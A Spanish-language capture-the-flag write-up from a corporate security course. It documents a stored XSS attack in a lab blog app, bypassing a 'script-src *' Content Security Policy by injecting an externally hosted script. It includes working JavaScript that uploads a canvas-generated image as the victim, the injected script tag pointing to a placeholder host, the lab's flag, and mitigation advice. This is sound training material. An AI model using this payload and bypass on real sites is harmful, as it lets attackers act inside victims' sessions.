![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-V%20XSS-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-4%20Lab%20Blog%20Hacklab-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-Stored%20XSS%20%2B%20CSP%20bypass-critical)

# 🖼️ Objetivo 4 — Laboratorio "Blog Hacklab" (Stored XSS → acción como la víctima)

> ℹ️ **Nota:** Entrega del **Módulo V** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar). Lab **#29** (HackLab 2024, slug `blog-hacklab`). *(No confundir con "Blog Hacklab v2" #43, que es otro lab — ver [su writeup](04b-extra-lab-blog-hacklab-v2.md) como extra.)*

---

## 🧠 Enunciado

> Blog donde los usuarios comentan. Usuario propio: `hacklab` / `hacklab2024`.
> **Objetivo: modificarle la foto de perfil al usuario `pepe`.**
> Disparador de ingeniería social: fuerza la visita de Pepe al blog (ingresando el dominio).

---

## 🔍 Análisis

App "Blog App" (Flask): home con **comentarios**, y **/profile** (editar bio + **foto de perfil** por upload a `/static/uploads/`).

- **Comentarios → HTML crudo** (sin escapar). Inyección confirmada.
- **CSP en todas las páginas: `script-src *`** → bloquea `<script>` inline y event-handlers (`onerror`/`onload`), pero **permite `<script src>` externo de cualquier host** (esa `*` es la falla).
- La foto de perfil se cambia con `POST /profile` (multipart, campo `profile_pic`) → cambia la foto **del usuario logueado**. **No hay IDOR** (no se puede pasar un user-id para editar a otro). El upload **valida/re-encodea** (acepta PNG/JPG/JPEG).

➡️ Para cambiar la foto de **Pepe** hay que ejecutar código **en el navegador de Pepe** (su sesión). Como la CSP bloquea inline, se usa un **`<script src>` externo**.

---

## 💥 Explotación

1. **Payload externo** (hosteado en un host que `script-src *` permite y que sirve `application/javascript`). Al correr en el navegador de Pepe, genera un **PNG válido con `<canvas>`** (para pasar la validación/re-encode del server) y lo sube a `/profile` con la sesión de Pepe:

```js
(function () {
  var c = document.createElement('canvas'); c.width = 8; c.height = 8;
  var x = c.getContext('2d'); x.fillStyle = '#e01b84'; x.fillRect(0, 0, 8, 8);
  c.toBlob(function (b) {
    var fd = new FormData();
    fd.append('profile_pic', b, 'hack.png');
    fetch('/profile', { method: 'POST', credentials: 'include', body: fd });
  }, 'image/png');
})();
```

2. Publicar un **comentario**: `<script src="https://<host>/payload.js"></script>`.
3. **Self-test:** al cargar la home como `hacklab`, mi propia foto cambió de `default.jpg` a `/static/uploads/<hash>.jpg` → confirma que el script externo ejecuta bajo la CSP y que el upload por canvas funciona.
4. Disparar la visita de Pepe. Al cargar su navegador la home (con mi comentario), el script le cambia la foto.

Resultado: el blog reveló el flag al detectar la foto de Pepe modificada:

```
44301e6c871eb9e21cfd16fd94e4fe90
```

---

## ✅ Resultado

| Dato | Valor |
|---|---|
| Vector | **Stored XSS** en comentario (HTML crudo) |
| Bypass CSP | `script-src *` permite `<script src>` externo (bloquea solo inline) |
| Acción | el JS, como Pepe, sube una foto (PNG de canvas) a `/profile` |
| **Flag** | `44301e6c871eb9e21cfd16fd94e4fe90` |

Juez: **válido** → laboratorio **Resuelto** (~6% lo resolvió). ✅

---

## 🛡️ Mitigación

- **Codificar la salida** de los comentarios (autoescape / `htmlspecialchars`) → el `<script>` jamás se convierte en tag real.
- **CSP correcta:** `script-src 'self'` o **nonces por request**, **nunca `*`** (que no restringe scripts externos → inútil contra un `<script src>` inyectado).
- **CSRF token** en `/profile` (el XSS same-origin lo esquivaría, pero sube la barrera contra abusos cross-site).
- Sanitización con lista blanca si se permite formato; cookies `HttpOnly`/`Secure`/`SameSite`.

> **Lección (igual que el v2):** `script-src *` da falsa sensación de seguridad. Lo que para el XSS importa es poder inyectar un `<script src>` externo, y `*` lo permite.
